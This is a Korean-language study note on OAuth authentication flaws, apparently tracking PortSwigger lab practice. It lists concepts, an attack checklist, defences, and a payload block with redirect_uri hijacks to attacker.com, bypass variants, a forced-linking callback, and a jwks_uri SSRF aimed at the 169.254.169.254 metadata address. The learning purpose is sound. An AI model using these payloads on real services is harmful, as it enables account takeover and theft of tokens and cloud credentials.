# OAuth 인증

- 원문 주제: OAuth authentication
- 공식 랩 목록: [LABS.md](../../LABS.md#oauth)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

OAuth는 제3자 로그인·권한 위임 프로토콜이다. 구현 결함이 많은 영역:

- `redirect_uri` 검증 부실 → 인가 코드/토큰을 공격자 주소로 탈취
- implicit flow에서 토큰 검증 부재 → 다른 사용자로 로그인
- `state` 파라미터 부재 → CSRF(강제 계정 연결)
- 동적 클라이언트 등록 악용 → SSRF 등

## 공격 흐름 / 체크리스트

1. OAuth 흐름(authorization code / implicit)과 파라미터를 파악한다.
2. `redirect_uri`를 공격자 도메인·경로로 바꿔 코드/토큰이 새는지 본다(부분 일치, 하위 경로 허용 등).
3. implicit flow면 클라이언트가 받은 토큰·프로필을 서버가 검증하는지 본다.
4. `state`가 없거나 검증 안 되면 강제 계정 연결 CSRF를 시도한다.
5. OpenID 동적 등록(`request_uri`, `jwks_uri`)으로 SSRF를 시험한다.

## 자주 쓰는 페이로드

```text
# redirect_uri 탈취
GET /auth?client_id=...&redirect_uri=https://attacker.com&response_type=code

# redirect_uri 우회 변형
&redirect_uri=https://VICTIM.com.attacker.com
&redirect_uri=https://VICTIM/callback/../redirect?url=https://attacker.com

# state 없는 강제 연결 (피해자에게 공격자 코드로 콜백시킴)
GET /oauth/callback?code=ATTACKER_CODE

# OpenID 동적 등록 SSRF
"jwks_uri":"http://169.254.169.254/..."
```

## 방어 방법

- `redirect_uri`를 **사전 등록된 값과 정확히 일치(exact match)**로만 허용한다.
- `state`(또는 PKCE)로 CSRF를 막는다.
- implicit flow 대신 PKCE 기반 authorization code flow를 쓴다.
- 서버가 토큰의 발급자·대상(aud)·클라이언트를 검증한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [OAuth implicit flow를 이용한 인증 우회](https://portswigger.net/web-security/oauth/lab-oauth-authentication-bypass-via-oauth-implicit-flow) |[풀이](01-oauth-authentication-bypass-via-oauth-implicit-flow.md) |
| ⬜ | 🟡 중급 | [OpenID 동적 클라이언트 등록을 이용한 SSRF](https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration) |[풀이](02-oauth-ssrf-via-openid-dynamic-client-registration.md) |
| ⬜ | 🟡 중급 | [OAuth 프로필 강제 연결](https://portswigger.net/web-security/oauth/lab-oauth-forced-oauth-profile-linking) |[풀이](03-oauth-forced-oauth-profile-linking.md) |
| ⬜ | 🟡 중급 | [redirect_uri를 이용한 OAuth 계정 탈취](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri) |[풀이](04-oauth-account-hijacking-via-redirect-uri.md) |
| ⬜ | 🟡 중급 | [오픈 리다이렉트로 OAuth 액세스 토큰 탈취하기](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect) |[풀이](05-oauth-stealing-oauth-access-tokens-via-an-open-redirect.md) |
| ⬜ | 🔴 고급 | [프록시 페이지로 OAuth 액세스 토큰 탈취하기](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page) |[풀이](06-oauth-stealing-oauth-access-tokens-via-a-proxy-page.md) |

## 참고

- [PortSwigger — OAuth authentication](https://portswigger.net/web-security/oauth)
